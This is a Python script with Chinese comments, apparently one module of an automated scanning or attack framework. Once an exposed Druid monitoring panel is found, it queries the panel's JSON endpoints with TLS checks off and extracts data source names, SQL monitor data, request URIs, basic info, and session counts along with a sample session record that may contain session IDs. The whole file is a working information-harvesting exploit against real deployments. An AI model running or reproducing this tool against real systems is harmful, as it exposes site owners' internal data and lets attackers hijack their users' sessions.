"""
druid_prober — Druid 监控面板暴露时提取信息
触发条件: source_leak 发现 /druid/index.html 可访问
动作: 调用 Druid JSON API 提取 Session、数据源、SQL 监控、URI 监控
"""
import sys
import os
import json
import re
import httpx

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))


def main():
    import argparse
    parser = argparse.ArgumentParser()
    parser.add_argument("--target", required=True)
    parser.add_argument("--db", required=True)
    parser.add_argument("--asset", required=True, help="Druid URL (e.g. https://example.com/druid/index.html)")
    args = parser.parse_args()

    base = "/".join(args.asset.rstrip("/").split("/")[:-1])  # → /druid
    if not base.endswith("/druid"):
        base = "/".join(args.asset.rstrip("/").split("/")[:-1])

    client = httpx.Client(timeout=10, verify=False, follow_redirects=True)
    findings = {}

    # 1. 数据源信息
    resp = client.get(f"{base}/datasource.json")
    if resp and resp.status_code == 200:
        try:
            ds = resp.json()
            ds_list = [d.get("name", str(d)) for d in ds.get("Content", ds)][:10]
            findings["datasources"] = ds_list
        except Exception:
            findings["datasources"] = "parse error"

    # 2. SQL 监控（可能含查询历史）
    resp = client.get(f"{base}/sql.json")
    if resp and resp.status_code == 200:
        try:
            sql_data = resp.json()
            sql_count = len(sql_data.get("Content", sql_data))
            findings["sql_queries"] = sql_count
        except Exception:
            pass

    # 3. URI 监控（含请求路径和参数）
    resp = client.get(f"{base}/weburi.json")
    if resp and resp.status_code == 200:
        try:
            uri_data = resp.json()
            uri_list = [u.get("URI", str(u)) for u in uri_data.get("Content", uri_data)[:30]]
            findings["uri_monitor"] = uri_list
        except Exception:
            pass

    # 4. Session 信息（含 Session ID）
    resp = client.get(f"{base}/websession.json")
    if resp and resp.status_code == 200:
        try:
            session_data = resp.json()
            session_count = len(session_data.get("Content", session_data))
            if session_count > 0:
                findings["active_sessions"] = session_count
                # 提取 Session ID 片段
                sessions = session_data.get("Content", session_data)
                if isinstance(sessions, list) and len(sessions) > 0:
                    findings["session_sample"] = str(sessions[0])[:200]
        except Exception:
            pass

    # 5. Spring 监控
    resp = client.get(f"{base}/spring.json")
    if resp and resp.status_code == 200:
        findings["spring_info"] = "accessible"

    # 6. 基本信息
    resp = client.get(f"{base}/basic.json")
    if resp and resp.status_code == 200:
        findings["basic_info"] = resp.text[:500]

    output = {
        "status": "ok" if findings else "partial",
        "action": "druid_prober",
        "findings": findings,
        "summary": _summary(findings)
    }
    print(json.dumps(output, ensure_ascii=False))


def _summary(f: dict) -> str:
    parts = []
    if "datasources" in f:
        parts.append(f"数据源:{len(f['datasources'])}")
    if "active_sessions" in f:
        parts.append(f"活跃Session:{f['active_sessions']}")
    if "uri_monitor" in f:
        parts.append(f"URI监控:{len(f['uri_monitor'])}")
    return " | ".join(parts) if parts else "Druid 可访问但无敏感数据"


if __name__ == "__main__":
    main()
